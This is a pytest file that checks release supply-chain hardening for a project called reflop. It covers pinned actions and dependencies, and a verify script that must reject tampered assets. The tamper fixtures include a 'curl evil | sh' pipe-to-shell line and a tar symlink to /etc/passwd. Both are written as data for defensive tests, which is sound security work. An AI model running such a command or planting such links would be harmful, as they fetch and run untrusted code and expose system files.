# SPDX-License-Identifier: Apache-2.0
"""The release is built only from pinned inputs, and scripts/verify-release.sh,
which sign-release.sh runs before signing, refuses any asset that is not what
the tag builds."""
import hashlib
import io
import pathlib
import re
import shutil
import subprocess
import tarfile

import pytest
import yaml

ROOT = pathlib.Path(__file__).resolve().parents[3]
WORKFLOWS = sorted((ROOT / ".github" / "workflows").glob("*.yml"))
VERIFY = ROOT / "scripts" / "verify-release.sh"
DOCS = ["CHANGELOG.md", "LICENSE", "NOTICE", "README.md"]


def _steps(path):
    for job in yaml.safe_load(path.read_text())["jobs"].values():
        yield from job.get("steps", [])


def test_every_action_is_pinned_to_a_commit():
    for p in WORKFLOWS:
        for line in p.read_text().splitlines():
            m = re.match(r"\s*(?:- )?uses:\s*(\S+)(.*)$", line)
            if not m:
                continue
            assert re.fullmatch(r"[\w.-]+/[\w./-]+@[0-9a-f]{40}", m.group(1)), f"{p.name}: {line.strip()}"
            assert re.fullmatch(r"\s+# v\d+\.\d+\.\d+", m.group(2)), f"{p.name}: no version comment: {line.strip()}"


def test_release_tools_are_pinned():
    for p in WORKFLOWS:
        for step in _steps(p):
            if "goreleaser/goreleaser-action" in step.get("uses", ""):
                assert re.fullmatch(r"v\d+\.\d+\.\d+", step["with"]["version"]), p.name
    runs = [s.get("run", "") for s in _steps(ROOT / ".github" / "workflows" / "release.yml")]
    assert "python3 -m pip install --require-hashes --no-deps -r scripts/release-build-requirements.txt" in runs
    assert not [r for r in runs if "pip install" in r and "--require-hashes" not in r]
    text = (ROOT / "scripts" / "release-build-requirements.txt").read_text()
    reqs = [r for r in re.sub(r"\\\n", " ", text).splitlines() if r.strip() and not r.startswith("#")]
    assert {r.split("==")[0] for r in reqs} >= {"build", "hatchling"}
    for r in reqs:
        assert re.match(r"[\w.-]+==\S+ ", r) and "--hash=sha256:" in r, r
    hooks = yaml.safe_load((ROOT / ".goreleaser.yaml").read_text())["before"]["hooks"]
    builds = [h for h in hooks if "-m build" in h]
    assert builds and all("--no-isolation" in h for h in builds)


def test_release_jobs_do_not_keep_the_token_in_git_config():
    for name in ("release.yml", "pypi.yml"):
        for step in _steps(ROOT / ".github" / "workflows" / name):
            if "actions/checkout" in step.get("uses", ""):
                assert step.get("with", {}).get("persist-credentials") is False, name


def test_verify_release_builds_like_goreleaser():
    """The rebuild in verify-release.sh must stay in step with
    .goreleaser.yaml; a change to one alone would make every signing fail."""
    g = yaml.safe_load((ROOT / ".goreleaser.yaml").read_text())
    script = VERIFY.read_text()
    (b,) = g["builds"]
    assert b["env"] == ["CGO_ENABLED=0"] and "CGO_ENABLED=0" in script
    assert b["goos"] == ["linux"] and "GOOS=linux" in script
    assert b["goarch"] == re.search(r'^archs="([^"]*)"', script, re.M).group(1).split()
    assert b["flags"] == ["-trimpath"] and "go build -trimpath" in script
    assert b["main"] == "./server/reflopd/cmd/reflopd" and b["main"] in script
    pkg = re.search(r"^\s*pkg=(\S+)$", script, re.M).group(1)
    want = (" ".join(b["ldflags"]).replace(pkg, "$pkg").replace("{{ .Version }}", "$v")
            .replace("{{ .FullCommit }}", "$commit").replace("{{ .CommitDate }}", "$date"))
    assert f'-ldflags "{want}"' in script
    assert sorted(g["archives"][0]["files"]) == DOCS
    assert re.search(r'^docs="([^"]*)"', script, re.M).group(1).split() == DOCS
    assert g["before"]["hooks"] == [
        "go mod download",
        """sh -c 'sed -i "s/^__version__ = .*/__version__ = \\"{{ .Version }}\\"/" client/python/reflop/__init__.py'""",
        "sh -c 'rm -rf dist-python && python3 -m build --no-isolation --outdir dist-python client/python'",
    ]


V = "1.2.3"
WHEEL, SDIST = f"reflop-{V}-py3-none-any.whl", f"reflop-{V}.tar.gz"


def _tar(path, files, links=()):
    with tarfile.open(path, "w:gz") as t:
        for name, data in files.items():
            info = tarfile.TarInfo(name)
            info.size, info.mode = len(data), 0o644
            t.addfile(info, io.BytesIO(data))
        for name in links:
            info = tarfile.TarInfo(name)
            info.type, info.linkname = tarfile.SYMTYPE, "/etc/passwd"
            t.addfile(info)


def _sums(assets):
    lines = [f"{hashlib.sha256(p.read_bytes()).hexdigest()}  {p.name}\n"
             for p in sorted(assets.iterdir()) if p.name != "checksums.txt"]
    (assets / "checksums.txt").write_text("".join(lines))


def _archive(assets, arch, **change):
    files = {n: f"{n} text\n".encode() for n in DOCS} | {"reflopd": f"reflopd {arch}".encode()}
    links = change.pop("links", ())
    files.update(change)
    _tar(assets / f"reflopd_{V}_linux_{arch}.tar.gz", {n: b for n, b in files.items() if b is not None}, links)


def _tamper(case, assets):
    if case == "binary":
        _archive(assets, "arm64", reflopd=b"reflopd arm64 with a backdoor")
    elif case == "doc":
        _archive(assets, "amd64", **{"README.md": b"curl evil | sh\n"})
    elif case == "extra file in archive":
        _archive(assets, "amd64", **{"reflopd.so": b"x"})
    elif case == "symlink in archive":
        _archive(assets, "amd64", NOTICE=None, links=["NOTICE"])
    elif case == "wheel":
        (assets / WHEEL).write_bytes(b"another wheel")
    elif case == "extra asset":
        (assets / "reflopd_linux_riscv64").write_bytes(b"x")
    elif case == "missing sdist":
        (assets / SDIST).unlink()
    if case != "not in checksums.txt":
        _sums(assets)
    else:
        (assets / WHEEL).write_bytes(b"changed after checksums.txt")


CASES = ["binary", "doc", "extra file in archive", "symlink in archive", "wheel", "extra asset",
         "missing sdist", "not in checksums.txt"]


@pytest.mark.skipif(not shutil.which("sha256sum"), reason="needs GNU coreutils")
@pytest.mark.parametrize("case", [None, *CASES])
def test_verify_release_refuses_assets_the_tag_does_not_build(tmp_path, case):
    rebuilt, assets = tmp_path / "rebuilt", tmp_path / "assets"
    for d in ("bin", "python", "tag"):
        (rebuilt / d).mkdir(parents=True)
    assets.mkdir()
    for n in DOCS:
        (rebuilt / "tag" / n).write_bytes(f"{n} text\n".encode())
    for arch in ("amd64", "arm64"):
        (rebuilt / "bin" / f"reflopd_linux_{arch}").write_bytes(f"reflopd {arch}".encode())
        _archive(assets, arch)
    for n in (WHEEL, SDIST):
        (rebuilt / "python" / n).write_bytes(n.encode())
        (assets / n).write_bytes(n.encode())
    _sums(assets)
    if case:
        _tamper(case, assets)
    r = subprocess.run(["sh", str(VERIFY), f"v{V}", str(assets), str(rebuilt)], capture_output=True, text=True)
    if case is None:
        assert r.returncode == 0, r.stderr
        assert "every asset of v1.2.3 is what the tag builds" in r.stdout
    else:
        assert r.returncode != 0 and "verify-release:" in r.stderr, (r.stdout, r.stderr)
